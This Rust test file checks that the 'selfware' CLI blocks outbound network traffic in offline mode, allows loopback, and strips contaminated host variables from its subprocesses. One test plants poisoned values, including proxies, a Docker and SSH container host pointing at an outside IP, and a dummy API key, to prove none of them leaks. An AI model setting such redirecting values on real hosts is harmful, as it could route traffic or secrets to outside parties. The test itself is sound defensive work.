        llm_doc_unconf.status.code(),
        Some(i32::from(selfware::errors::EXIT_CONFIG_ERROR)),
        "unconfigured llm-doctor must exit 2 (EXIT_CONFIG_ERROR)"
    );
    let llm_doc_json: serde_json::Value =
        serde_json::from_slice(&llm_doc_unconf.stdout).expect("parse unconfigured llm-doctor JSON");
    assert_eq!(llm_doc_json["status"], "unconfigured");
    assert_eq!(llm_doc_json["readiness_level"], "unconfigured");
    assert_eq!(
        canary_hits.load(Ordering::SeqCst),
        0,
        "unconfigured diagnostic commands must make 0 outbound HTTP connections"
    );

    stop_canary.store(true, Ordering::SeqCst);
}

#[test]
fn t1_subprocess_offline_boot_and_doctor_probes_enforce_zero_egress_and_allow_loopback() {
    use std::sync::atomic::Ordering;

    let env = IsolatedSelfwareEnv::new();
    std::fs::write(
        env.work_dir.join("Cargo.toml"),
        "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n",
    )
    .expect("seed workspace Cargo.toml");
    std::fs::create_dir_all(env.work_dir.join("src")).expect("seed workspace src/");

    let (canary_proxy, canary_hits, stop_canary) = spawn_tcp_canary_listener();
    let (loopback_ep, loopback_hits, stop_loopback) = spawn_ready_loopback_llm_server();

    let remote_cfg = env.write_config(
        "remote.toml",
        "endpoint = \"https://remote-provider.example.test/v1\"\nmodel = \"remote-coder\"\napi_key = \"sk-test-dummy-token\"\n",
    );
    let loopback_cfg = env.write_config(
        "loopback.toml",
        &format!("endpoint = \"{loopback_ep}\"\nmodel = \"ready-coder\"\n"),
    );

    let offline_cmd = |cfg_path: &std::path::Path| {
        let mut cmd = env.cmd();
        cmd.env("HTTP_PROXY", &canary_proxy)
            .env("HTTPS_PROXY", &canary_proxy)
            .env("http_proxy", &canary_proxy)
            .env("https_proxy", &canary_proxy)
            .env("NO_PROXY", "127.0.0.1,localhost")
            .env("no_proxy", "127.0.0.1,localhost")
            .arg("--offline")
            .arg("--config")
            .arg(cfg_path);
        cmd
    };

    // 1. Non-loopback `--offline` probes MUST all fail closed with exit 5 (`EXIT_SAFETY_ERROR`)
    //    and 0 outbound proxy/network hits — even under `--report-only`!
    for subcmd_args in [
        &["boot", "--check", "--json"][..],
        &["--output-format", "json", "doctor"][..],
        &["--output-format", "json", "doctor", "--report-only"][..],
        &["--output-format", "json", "llm-doctor"][..],
        &["--output-format", "json", "llm-doctor", "--report-only"][..],
    ] {
        let out = offline_cmd(&remote_cfg)
            .args(subcmd_args)
            .output()
            .unwrap_or_else(|e| panic!("spawn offline {:?}: {e}", subcmd_args));
        let stdout = String::from_utf8_lossy(&out.stdout);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(
            out.status.code(),
            Some(i32::from(selfware::errors::EXIT_SAFETY_ERROR)),
            "`selfware --offline {}` against remote endpoint must exit 5 (EXIT_SAFETY_ERROR)\nstdout:\n{stdout}\nstderr:\n{stderr}",
            subcmd_args.join(" ")
        );
        let parsed: serde_json::Value = serde_json::from_str(&stdout).unwrap_or_else(|e| {
            panic!(
                "invalid JSON from `selfware --offline {}` ({e}):\n{stdout}",
                subcmd_args.join(" ")
            )
        });
        assert!(
            parsed.to_string().contains("offline_egress_blocked"),
            "expected `offline_egress_blocked` in JSON output for {:?}: {parsed}",
            subcmd_args
        );
        assert_eq!(
            canary_hits.load(Ordering::SeqCst),
            0,
            "`selfware --offline {}` leaked outbound network traffic!",
            subcmd_args.join(" ")
        );
    }

    // 2. `--offline boot --auto` under simulated hardware (where unverified fit falls back to hosted
    //    `openrouter-free`) refuses hosted plan BEFORE writing any config file (exit 5, 0 egress).
    let auto_offline_cfg = env.work_dir.join("offline_auto_boot.toml");
    let auto_out = env
        .cmd()
        .env("HTTP_PROXY", &canary_proxy)
        .env("HTTPS_PROXY", &canary_proxy)
        .env(
            "SELFWARE_SIMULATE_HARDWARE_JSON",
            discrete_rtx3060_low_host_ram_json(),
        )
        .arg("--offline")
        .arg("--config")
        .arg(&auto_offline_cfg)
        .args(["boot", "--auto"])
        .output()
        .expect("spawn selfware --offline boot --auto");
    assert_eq!(
        auto_out.status.code(),
        Some(i32::from(selfware::errors::EXIT_SAFETY_ERROR)),
        "`selfware --offline boot --auto` falling back to hosted card must fail closed with exit 5: {}",
        String::from_utf8_lossy(&auto_out.stderr)
    );
    assert!(
        String::from_utf8_lossy(&auto_out.stderr).contains("offline_egress_blocked"),
        "expected offline_egress_blocked diagnostic on stderr"
    );
    assert!(
        !auto_offline_cfg.exists(),
        "offline hosted refusal must never write hosted config to disk"
    );
    assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

    // 3. Loopback `--offline llm-doctor --output-format json` and `--offline doctor --output-format json`
    //    execute full readiness probes against `127.0.0.1` cleanly (`0` canary egress).
    let loopback_out = offline_cmd(&loopback_cfg)
        .args(["--output-format", "json", "llm-doctor"])
        .output()
        .expect("spawn selfware --offline llm-doctor against loopback mock");
    let lb_stdout = String::from_utf8_lossy(&loopback_out.stdout);
    let lb_stderr = String::from_utf8_lossy(&loopback_out.stderr);
    assert!(
        loopback_out.status.success(),
        "loopback `--offline llm-doctor` failed (code={:?})\nstdout:\n{lb_stdout}\nstderr:\n{lb_stderr}",
        loopback_out.status.code()
    );
    let lb_json: serde_json::Value =
        serde_json::from_str(&lb_stdout).expect("parse loopback llm-doctor JSON");
    assert_eq!(lb_json["ok"], true, "{lb_json}");
    assert_eq!(lb_json["healthy"], true, "{lb_json}");
    assert_eq!(lb_json["coding_ready"], true, "{lb_json}");
    assert!(
        loopback_hits.load(Ordering::SeqCst) >= 2,
        "expected live loopback readiness probes to hit 127.0.0.1 server"
    );
    assert_eq!(
        canary_hits.load(Ordering::SeqCst),
        0,
        "loopback `--offline llm-doctor` must never touch external proxy"
    );

    // 4. `init --with-boot-assistant` exits non-zero (EXIT_SAFETY_ERROR = 5 under `--offline`
    //    when uncached) instead of returning 0 after saving `selfware.toml` without downloading
    //    the requested boot-assistant model (`src/cli/mod.rs:11363`).
    let init_env = IsolatedSelfwareEnv::new();
    let init_out = init_env
        .cmd()
        .env("HTTP_PROXY", &canary_proxy)
        .env("HTTPS_PROXY", &canary_proxy)
        .args([
            "--offline",
            "init",
            "--template",
            "rust",
            "--with-boot-assistant",
        ])
        .output()
        .expect("spawn selfware --offline init --template rust --with-boot-assistant");
    assert!(
        init_env.work_dir.join("selfware.toml").is_file(),
        "`init --template rust` saves selfware.toml before boot-assistant download"
    );
    assert_eq!(
        init_out.status.code(),
        Some(i32::from(selfware::errors::EXIT_SAFETY_ERROR)),
        "`init --with-boot-assistant` must exit non-zero when boot-assistant download fails: stderr={}",
        String::from_utf8_lossy(&init_out.stderr)
    );
    assert!(
        String::from_utf8_lossy(&init_out.stderr).contains("Boot-assistant download failed"),
        "expected explicit boot-assistant download failure message, got: {}",
        String::from_utf8_lossy(&init_out.stderr)
    );
    assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

    // 5. Non-offline `init --with-boot-assistant` failing on an unreachable download proxy
    //    MUST NOT misclassify as `EXIT_CONFIG_ERROR` (2) (`src/cli/mod.rs:11379`).
    let closed_proxy_port = {
        let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind ephemeral port");
        listener.local_addr().expect("local_addr").port()
    };
    let closed_proxy = format!("http://127.0.0.1:{closed_proxy_port}");
    let dl_fail_env = IsolatedSelfwareEnv::new();
    let dl_fail_out = dl_fail_env
        .cmd()
        .env("HTTP_PROXY", &closed_proxy)
        .env("HTTPS_PROXY", &closed_proxy)
        .env("http_proxy", &closed_proxy)
        .env("https_proxy", &closed_proxy)
        .env("NO_PROXY", "")
        .env("no_proxy", "")
        .args(["init", "--template", "rust", "--with-boot-assistant"])
        .output()
        .expect("spawn selfware init --template rust --with-boot-assistant against closed proxy");
    assert!(
        dl_fail_env.work_dir.join("selfware.toml").is_file(),
        "`init --template rust` saves selfware.toml before boot-assistant download"
    );
    assert!(
        !dl_fail_out.status.success(),
        "`init --with-boot-assistant` must exit non-zero on download failure"
    );
    assert_ne!(
        dl_fail_out.status.code(),
        Some(i32::from(selfware::errors::EXIT_CONFIG_ERROR)),
        "failed `--with-boot-assistant` download must NOT return EXIT_CONFIG_ERROR (2): stderr={}",
        String::from_utf8_lossy(&dl_fail_out.stderr)
    );
    assert_eq!(
        dl_fail_out.status.code(),
        Some(i32::from(selfware::errors::EXIT_API_ERROR)),
        "failed `--with-boot-assistant` network download should return EXIT_API_ERROR (4): stderr={}",
        String::from_utf8_lossy(&dl_fail_out.stderr)
    );

    stop_canary.store(true, Ordering::SeqCst);
    stop_loopback.store(true, Ordering::SeqCst);
}

#[test]
fn t1_isolated_selfware_env_scrubs_contaminated_host_variables() {
    use std::sync::atomic::Ordering;

    const CHILD_SENTINEL: &str = "SELFWARE_TEST_CONTAMINATED_HOST_CHILD";
    let poisoned_vars: &[(&str, &str)] = &[
        ("SELFWARE_OFFLINE", "1"),
        ("SELFWARE_PROFILE", "poison"),
        ("OPENAI_API_KEY", "sk-host-leak"),
        ("OTEL_EXPORTER_OTLP_ENDPOINT", "http://198.51.100.9:4317"),
        ("DOCKER_HOST", "tcp://198.51.100.9:2375"),
        ("DOCKER_CONTEXT", "poison-remote"),
        (
            "CONTAINER_HOST",
            "ssh://poison@198.51.100.9/run/podman.sock",
        ),
        ("SSL_CERT_FILE", "/nonexistent/symlink.pem"),
        ("SSL_CERT_DIR", "/nonexistent/cert_dir"),
        ("REQUESTS_CA_BUNDLE", "/nonexistent/symlink.pem"),
        ("CURL_CA_BUNDLE", "/nonexistent/symlink.pem"),
        ("SELFWARE_FORCE_ISA", "bogus"),
        ("SELFWARE_SKIP_ENDPOINT_PREFLIGHT", "1"),
        ("SELFWARE_YOLO", "1"),
        ("SELFWARE_CONTAINER_RUNTIME", "bogus-runtime"),
        ("HTTP_PROXY", "http://198.51.100.9:8888"),
        ("HTTPS_PROXY", "http://198.51.100.9:8888"),
        ("RUST_LOG", "trace"),
    ];

    if std::env::var(CHILD_SENTINEL).as_deref() != Ok("1") {
        let exe = std::env::current_exe().expect("locate current test executable");
        let mut child = std::process::Command::new(exe);
        child.env(CHILD_SENTINEL, "1");
        for &(k, v) in poisoned_vars {
            child.env(k, v);
        }
        child.args([
            "--exact",
            "tier1_cli_and_schemas::t1_isolated_selfware_env_scrubs_contaminated_host_variables",
            "--nocapture",
        ]);
        let out = child
            .output()
            .expect("spawn contaminated-host child test runner");
        assert!(
            out.status.success(),
            "contaminated-host child failed (status={:?})\nstdout:\n{}\nstderr:\n{}",
            out.status.code(),
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        return;
    }

    // Inside the dedicated contaminated-host child process: verify every poisoned variable
    // really exists in our parent process environment before testing `IsolatedSelfwareEnv::cmd()`.
    for &(k, expected) in poisoned_vars {
        assert_eq!(
            std::env::var(k).as_deref(),
            Ok(expected),
            "contaminated child missing expected parent env {k}"
        );
    }

    let env = IsolatedSelfwareEnv::new();
    assert!(env.xdg_cache.is_dir(), "XDG_CACHE_HOME dir must exist");
    assert!(env.xdg_state.is_dir(), "XDG_STATE_HOME dir must exist");

    // 1. Inspect the underlying `std::process::Command` constructed by `IsolatedSelfwareEnv::cmd()`:
    //    `env_clear()` must have stripped the parent environment so NO poisoned variable is present,
    //    and every isolated path variable points inside `IsolatedSelfwareEnv`.
    let std_cmd = env.std_cmd();
    let configured_envs: std::collections::HashMap<String, Option<std::ffi::OsString>> = std_cmd
        .get_envs()
        .map(|(k, v)| {
            (
                k.to_string_lossy().into_owned(),
                v.map(|s| s.to_os_string()),
            )
        })
        .collect();
    for &(k, _) in poisoned_vars {
        assert!(
            !configured_envs.contains_key(k),
            "poisoned host variable `{k}` leaked into IsolatedSelfwareEnv::cmd(): {configured_envs:?}"
        );
    }
    for (expected_key, expected_path) in [
        ("HOME", &env.home),
        ("USERPROFILE", &env.home),
        ("XDG_CONFIG_HOME", &env.xdg_config),
        ("XDG_DATA_HOME", &env.xdg_data),
        ("XDG_CACHE_HOME", &env.xdg_cache),
        ("XDG_STATE_HOME", &env.xdg_state),
        ("APPDATA", &env.xdg_config),
        ("LOCALAPPDATA", &env.xdg_data),
        ("SELFWARE_BOOT_DIR", &env.boot_dir),
        ("TMPDIR", &env.tmp_dir),
        ("TMP", &env.tmp_dir),
        ("TEMP", &env.tmp_dir),
    ] {
        assert_eq!(
            configured_envs.get(expected_key).and_then(|v| v.as_deref()),
            Some(expected_path.as_os_str()),
            "`{expected_key}` must point to isolated directory"
        );
    }

    // 2. End-to-end subprocess checks through `env.cmd()`:
    //    - `engine probe --json` must succeed cleanly (if `SELFWARE_FORCE_ISA=bogus` or
    //      `SELFWARE_PROFILE=poison` leaked, startup/hardware probe would fail or alter behavior).
    let hw_json = env.run_json(&["engine", "probe", "--json"]);
    assert!(
        hw_json["hardware"]["cpu_isa"]
            .as_str()
            .is_some_and(|s| !s.is_empty()),
        "expected valid hardware.cpu_isa JSON: {hw_json}"
    );

    //    - `llm-doctor --output-format json` against a live loopback mock must succeed cleanly
    //      (if `SSL_CERT_FILE=/nonexistent/symlink.pem` or `HTTP_PROXY=http://198.51.100.9:8888`
    //      or `SELFWARE_PROFILE=poison` leaked, HTTP client construction or probing would fail!).
    let (loopback_ep, loopback_hits, stop_loopback) = spawn_ready_loopback_llm_server();
    let cfg = env.write_config(
        "clean_subproc.toml",
        &format!("endpoint = \"{loopback_ep}\"\nmodel = \"ready-coder\"\n"),
    );
    let doc_out = env
        .cmd()
        .arg("--config")
        .arg(&cfg)
        .args(["--output-format", "json", "llm-doctor"])
        .output()
        .expect("run llm-doctor in scrubbed subprocess");
    assert!(
        doc_out.status.success(),
        "scrubbed llm-doctor failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&doc_out.stdout),
        String::from_utf8_lossy(&doc_out.stderr)
    );
    assert!(
        loopback_hits.load(Ordering::SeqCst) >= 1,
        "SELFWARE_SKIP_ENDPOINT_PREFLIGHT=1 must not leak and skip live readiness probe"
    );

    //    - Verify `SELFWARE_OFFLINE=1` and `OPENAI_API_KEY=sk-host-leak` did NOT leak:
    //      against a closed local proxy to a non-loopback endpoint, `llm-doctor` must attempt
    //      normal online diagnosis (failing with connection error, NOT `offline_egress_blocked`!).
    let closed_port = {
        let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        l.local_addr().unwrap().port()
    };
    let closed_proxy = format!("http://127.0.0.1:{closed_port}");
    let remote_cfg = env.write_config(
        "online_check.toml",
        "endpoint = \"http://remote-check.example.test/v1\"\nmodel = \"remote-coder\"\n",
    );
    let online_out = env
        .cmd()
        .env("HTTP_PROXY", &closed_proxy)
        .env("http_proxy", &closed_proxy)
        .arg("--config")
        .arg(&remote_cfg)
        .args(["--output-format", "json", "llm-doctor"])
        .output()
        .expect("run online llm-doctor via explicit closed proxy");
    let combined = format!(
        "{}\n{}",
        String::from_utf8_lossy(&online_out.stdout),
        String::from_utf8_lossy(&online_out.stderr)
    );
    assert!(
        !combined.contains("offline_egress_blocked"),
        "host SELFWARE_OFFLINE=1 leaked into subprocess: {combined}"
    );
    assert!(
        !combined.contains("sk-host-leak"),
        "host OPENAI_API_KEY leaked into subprocess output: {combined}"
    );

    stop_loopback.store(true, Ordering::SeqCst);
}

#[test]
fn t1_subprocess_boot_model_env_plus_hosted_model_override_refuses_exit_6_zero_egress() {
    use std::sync::atomic::Ordering;

    let env = IsolatedSelfwareEnv::new();
    let (canary_proxy, canary_hits, stop_canary) = spawn_tcp_canary_listener();

    let contaminated_cmd = |env: &IsolatedSelfwareEnv| {
        let mut cmd = env.cmd();
        cmd.env("SELFWARE_BOOT_MODEL", "lfm3-1.7b-gsq-1gb")
            .env("HTTP_PROXY", &canary_proxy)
            .env("HTTPS_PROXY", &canary_proxy)
            .env("http_proxy", &canary_proxy)
            .env("https_proxy", &canary_proxy);
        cmd
    };

    // 1. Text mode `-p`, `run`, `--yolo`, `--daemon`, `--unattended` with `SELFWARE_BOOT_MODEL` + `--model custom-cloud-model`
    //    must fail closed with exit 6 (`EXIT_CONFIRMATION_REQUIRED`) and 0 network connections.
    for argv in [
        &["--model", "custom-cloud-model", "-p", "hello"][..],
        &["--model", "custom-cloud-model", "run", "hello"][..],
        &["--yolo", "--model", "custom-cloud-model", "-p", "hello"][..],
        &["--daemon", "--model", "custom-cloud-model", "-p", "hello"][..],
        &[
            "--unattended",
            "--model",
            "custom-cloud-model",
            "-p",
            "hello",
        ][..],
    ] {
        let out = contaminated_cmd(&env)
            .args(argv)
            .output()
            .unwrap_or_else(|e| panic!("spawn contaminated {:?}: {e}", argv));
        let stdout = String::from_utf8_lossy(&out.stdout);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(
            out.status.code(),
            Some(i32::from(selfware::errors::EXIT_CONFIRMATION_REQUIRED)),
            "expected exit 6 for SELFWARE_BOOT_MODEL + {:?}; stdout={stdout}\nstderr={stderr}",
            argv
        );
        assert!(
            stderr.contains("SELFWARE_BOOT_MODEL") && stderr.contains("--endpoint"),
            "expected conflict explanation on stderr for {:?}:\n{stderr}",
            argv
        );
        assert_eq!(
            canary_hits.load(Ordering::SeqCst),
            0,
            "zero network connections may occur under SELFWARE_BOOT_MODEL + {:?}",
            argv
        );
    }

    // 2. JSON mode with `--model custom-cloud-model` emits valid `SessionResult` (`exit_status: 6`, `0` egress).
    let json_out = contaminated_cmd(&env)
        .args([
            "--output-format",
            "json",
            "--model",
            "custom-cloud-model",
            "-p",
            "hello",
        ])
        .output()
        .expect("spawn contaminated --output-format json");
    assert_eq!(
        json_out.status.code(),
        Some(i32::from(selfware::errors::EXIT_CONFIRMATION_REQUIRED))
    );
    let json_val: serde_json::Value = serde_json::from_slice(&json_out.stdout)
        .expect("contaminated JSON refusal must emit valid SessionResult JSON on stdout");
    assert_eq!(
        json_val["exit_status"],
        i32::from(selfware::errors::EXIT_CONFIRMATION_REQUIRED)
    );
    assert_eq!(json_val["model"], "custom-cloud-model");
    assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

    // 3. Stream-JSON mode with `SELFWARE_MODEL=custom-cloud-model` emits pure NDJSON (`exit 6`, `0` egress).
    let stream_out = contaminated_cmd(&env)
        .env("SELFWARE_MODEL", "custom-cloud-model")
        .args(["--output-format", "stream-json", "-p", "hello"])
        .output()
        .expect("spawn contaminated SELFWARE_MODEL stream-json");
    assert_eq!(
        stream_out.status.code(),
        Some(i32::from(selfware::errors::EXIT_CONFIRMATION_REQUIRED))
    );
    let stream_stdout = String::from_utf8_lossy(&stream_out.stdout);
    let lines: Vec<serde_json::Value> = stream_stdout
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|l| serde_json::from_str(l).expect("valid NDJSON line"))
        .collect();
    assert!(!lines.is_empty());
    assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

    // 4. Diagnostic commands (`doctor`, `llm-doctor`, `boot --check`) also fail closed with exit 6 and 0 egress.
    for diag_argv in [
        &[
            "--model",
            "custom-cloud-model",
            "--output-format",
            "json",
            "doctor",
        ][..],
        &[
            "--model",
            "custom-cloud-model",
            "--output-format",
            "json",
            "llm-doctor",
        ][..],
        &["--model", "custom-cloud-model", "boot", "--check", "--json"][..],
    ] {
        let diag_out = contaminated_cmd(&env)
            .args(diag_argv)
            .output()
            .unwrap_or_else(|e| panic!("spawn contaminated {:?}: {e}", diag_argv));
        assert_eq!(
            diag_out.status.code(),
            Some(i32::from(selfware::errors::EXIT_CONFIRMATION_REQUIRED)),
            "expected exit 6 for contaminated {:?}; stdout={}\nstderr={}",
            diag_argv,
            String::from_utf8_lossy(&diag_out.stdout),
            String::from_utf8_lossy(&diag_out.stderr)
        );
        let _: serde_json::Value = serde_json::from_slice(&diag_out.stdout)
            .expect("contaminated JSON diagnostic refusal must emit valid JSON on stdout");
        assert_eq!(canary_hits.load(Ordering::SeqCst), 0);
    }

    stop_canary.store(true, Ordering::SeqCst);
}

#[test]
fn t1_subprocess_config_file_offline_mode_blocks_remote_otlp_before_init_tracing() {
    use std::sync::atomic::Ordering;

    let (canary_proxy, canary_hits, stop_canary) = spawn_tcp_canary_listener();
    let offline_toml = "[agent]\noffline_mode = true\n";

    let assert_otlp_blocked_without_cli_offline = |out: std::process::Output, label: &str| {
        let stdout = String::from_utf8_lossy(&out.stdout);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            out.status.success(),
            "{label} failed (code={:?})\nstdout:\n{stdout}\nstderr:\n{stderr}",
            out.status.code()
        );
        assert!(
                stderr.contains("Disabled remote OTLP exporter")
                    && stderr.contains("offline_egress_blocked"),
                "{label}: expected `Disabled remote OTLP exporter` + `offline_egress_blocked` during init_tracing(), got stderr:\n{stderr}"
            );
        let parsed: serde_json::Value = serde_json::from_str(&stdout)
            .unwrap_or_else(|e| panic!("{label}: expected pure JSON stdout ({e}):\n{stdout}"));
        assert!(parsed.is_object(), "{label}: expected JSON object");
        assert_eq!(
            canary_hits.load(Ordering::SeqCst),
            0,
            "{label}: remote OTLP or outbound network connection leaked!"
        );
    };

    // 1. Default `<cwd>/selfware.toml` with `[agent]\noffline_mode = true` and NO `--offline` flag.
    let env_cwd = IsolatedSelfwareEnv::new();
    env_cwd.write_config("selfware.toml", offline_toml);
    let out_cwd = env_cwd
        .cmd()
        .env("RUST_LOG", "warn")
        .env("OTEL_EXPORTER_OTLP_ENDPOINT", "http://198.51.100.1:4317")
        .env("HTTP_PROXY", &canary_proxy)
        .env("HTTPS_PROXY", &canary_proxy)
        .args(["engine", "probe", "--json"])
        .output()
        .expect("run with cwd selfware.toml offline_mode=true");
    assert_otlp_blocked_without_cli_offline(out_cwd, "cwd selfware.toml");

    // 2. Explicit `--config <path>` with `[agent]\noffline_mode = true` and NO `--offline` flag.
    let env_explicit = IsolatedSelfwareEnv::new();
    let explicit_cfg = env_explicit.write_config("custom_offline.toml", offline_toml);
    let out_explicit = env_explicit
        .cmd()
        .env("RUST_LOG", "warn")
        .env("OTEL_EXPORTER_OTLP_ENDPOINT", "http://198.51.100.1:4317")
        .env("HTTP_PROXY", &canary_proxy)
        .env("HTTPS_PROXY", &canary_proxy)
        .arg("--config")
        .arg(&explicit_cfg)
        .args(["engine", "probe", "--json"])
        .output()
        .expect("run with --config offline_mode=true");
    assert_otlp_blocked_without_cli_offline(out_explicit, "--config custom_offline.toml");

    // 3. `SELFWARE_CONFIG` env var with `[agent]\noffline_mode = true` and NO `--offline` flag.
    let env_var_env = IsolatedSelfwareEnv::new();
    let env_cfg_path = env_var_env.tmp_dir.join("env_offline.toml");
    std::fs::write(&env_cfg_path, offline_toml).expect("write env_offline.toml");
    let out_env_cfg = env_var_env
        .cmd()
        .env("RUST_LOG", "warn")
        .env("SELFWARE_CONFIG", &env_cfg_path)
        .env("OTEL_EXPORTER_OTLP_ENDPOINT", "http://198.51.100.1:4317")
        .env("HTTP_PROXY", &canary_proxy)
        .env("HTTPS_PROXY", &canary_proxy)
        .args(["engine", "probe", "--json"])
        .output()
        .expect("run with SELFWARE_CONFIG offline_mode=true");
    assert_otlp_blocked_without_cli_offline(out_env_cfg, "SELFWARE_CONFIG");

    // 4. `-C <workdir>` where `<workdir>/selfware.toml` sets `[agent]\noffline_mode = true`
    //    and `original_cwd` has no `selfware.toml`, with NO `--offline` flag.
    let env_wd = IsolatedSelfwareEnv::new();
    let sub_wd = env_wd.tmp_dir.join("sub_garden");
    std::fs::create_dir_all(&sub_wd).expect("create sub_garden");
    std::fs::write(sub_wd.join("selfware.toml"), offline_toml)
        .expect("write sub_garden/selfware.toml");
    let out_wd = env_wd
        .cmd()
        .env("RUST_LOG", "warn")
        .env("OTEL_EXPORTER_OTLP_ENDPOINT", "http://198.51.100.1:4317")
        .env("HTTP_PROXY", &canary_proxy)
        .env("HTTPS_PROXY", &canary_proxy)
        .arg("-C")
        .arg(&sub_wd)
        .args(["engine", "probe", "--json"])
        .output()
        .expect("run with -C sub_garden offline_mode=true");
    assert_otlp_blocked_without_cli_offline(out_wd, "-C workdir selfware.toml");

    // 5. Default user config `<HOME>/.config/selfware/config.toml` with `[agent]\noffline_mode = true`.
    let env_home = IsolatedSelfwareEnv::new();
    let home_cfg_dir = env_home.home.join(".config").join("selfware");
    std::fs::create_dir_all(&home_cfg_dir).expect("create home .config/selfware");
    std::fs::write(home_cfg_dir.join("config.toml"), offline_toml).expect("write home config.toml");
    let out_home = env_home
        .cmd()
        .env("RUST_LOG", "warn")
        .env("OTEL_EXPORTER_OTLP_ENDPOINT", "http://198.51.100.1:4317")
        .env("HTTP_PROXY", &canary_proxy)
        .env("HTTPS_PROXY", &canary_proxy)
        .args(["engine", "probe", "--json"])
        .output()
        .expect("run with HOME/.config/selfware/config.toml offline_mode=true");
    assert_otlp_blocked_without_cli_offline(out_home, "HOME/.config/selfware/config.toml");

    stop_canary.store(true, Ordering::SeqCst);
}

#[test]
fn t1_subprocess_boot_auto_and_guide_emit_pure_json_and_ndjson_without_prose() {
    let env = IsolatedSelfwareEnv::new();

    // 1. `boot --auto --json --config <tmp>` under simulated hardware emits one pure JSON object.
    let cfg_auto = env.work_dir.join("boot_auto_json.toml");
    let auto_out = env
        .cmd()
        .env(
            "SELFWARE_SIMULATE_HARDWARE_JSON",
            discrete_rtx3060_low_host_ram_json(),
        )
        .arg("--config")
        .arg(&cfg_auto)
        .args(["boot", "--auto", "--json"])
        .output()
        .expect("run boot --auto --json --config");
    let auto_stdout = String::from_utf8_lossy(&auto_out.stdout);
    let auto_stderr = String::from_utf8_lossy(&auto_out.stderr);
    assert!(
        auto_out.status.success(),
        "`boot --auto --json --config` failed (code={:?})\nstdout:\n{auto_stdout}\nstderr:\n{auto_stderr}",
        auto_out.status.code()
    );
    assert!(
        cfg_auto.is_file(),
        "expected written config at {}",
        cfg_auto.display()
    );
    let auto_json: serde_json::Value = serde_json::from_str(&auto_stdout).unwrap_or_else(|e| {
        panic!("`boot --auto --json` stdout must be pure valid JSON ({e}):\n{auto_stdout}")
    });
    assert!(auto_json.is_object(), "expected JSON object: {auto_json}");
    assert!(
        auto_json["card_name"]
            .as_str()
            .is_some_and(|s| !s.is_empty()),
        "expected card_name in BootAutoReport: {auto_json}"
    );
    assert!(
        auto_json["readiness_level"]
            .as_str()
            .is_some_and(|s| !s.is_empty()),
        "expected readiness_level in BootAutoReport: {auto_json}"
    );

    // 2. `--output-format json boot --auto --guide --config <tmp>` emits strictly one valid JSON document
    //    with zero mixed `boot --auto` prose on stdout.
    let cfg_guide_json = env.work_dir.join("boot_auto_guide_json.toml");
    let guide_json_out = env
        .cmd()
        .env(
            "SELFWARE_SIMULATE_HARDWARE_JSON",
            discrete_rtx3060_low_host_ram_json(),
        )
        .args(["--output-format", "json", "--config"])
        .arg(&cfg_guide_json)
        .args(["boot", "--auto", "--guide"])
        .output()
        .expect("run --output-format json boot --auto --guide");
    let guide_json_stdout = String::from_utf8_lossy(&guide_json_out.stdout);
    assert!(
        cfg_guide_json.is_file(),
        "expected written config at {}",
        cfg_guide_json.display()
    );
    assert!(
        !guide_json_stdout.contains("autonomous pure-Rust PC discovery"),
        "human prose leaked onto JSON stdout:\n{guide_json_stdout}"
    );
    let parsed_guide_json: serde_json::Value =
        serde_json::from_str(&guide_json_stdout).unwrap_or_else(|e| {
            panic!(
                "`--output-format json boot --auto --guide` stdout must be strictly one valid JSON document ({e}):\n{guide_json_stdout}"
            )
        });
    assert!(
        parsed_guide_json.is_object(),
        "expected single JSON object: {parsed_guide_json}"
    );

    // 3. `--output-format stream-json boot --auto --guide --config <tmp>` emits strictly valid NDJSON
    //    lines on stdout (line 0: `{"type":"boot_auto","data":...}`) with zero mixed prose.
    let cfg_guide_stream = env.work_dir.join("boot_auto_guide_stream.toml");
    let guide_stream_out = env
        .cmd()
        .env(
            "SELFWARE_SIMULATE_HARDWARE_JSON",
            discrete_rtx3060_low_host_ram_json(),
        )
        .args(["--output-format", "stream-json", "--config"])
        .arg(&cfg_guide_stream)
        .args(["boot", "--auto", "--guide"])
        .output()
        .expect("run --output-format stream-json boot --auto --guide");
    let guide_stream_stdout = String::from_utf8_lossy(&guide_stream_out.stdout);
    assert!(
        cfg_guide_stream.is_file(),
        "expected written config at {}",
        cfg_guide_stream.display()
    );
    assert!(
        !guide_stream_stdout.contains("autonomous pure-Rust PC discovery"),
        "human prose leaked onto stream-json stdout:\n{guide_stream_stdout}"
    );
    let ndjson_lines: Vec<serde_json::Value> = guide_stream_stdout
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|line| {
            serde_json::from_str(line).unwrap_or_else(|e| {
                panic!(
                    "non-JSON line in `--output-format stream-json boot --auto --guide` stdout ({e}):\n{line}"
                )
            })
        })
        .collect();
    assert!(
        ndjson_lines.len() >= 2,
        "expected at least 2 NDJSON lines (`boot_auto` + guide output), got {}:\n{guide_stream_stdout}",
        ndjson_lines.len()
    );
    assert_eq!(ndjson_lines[0]["type"], "boot_auto");
    assert!(ndjson_lines[0]["data"]["card_name"]
        .as_str()
        .is_some_and(|s| !s.is_empty()));
}
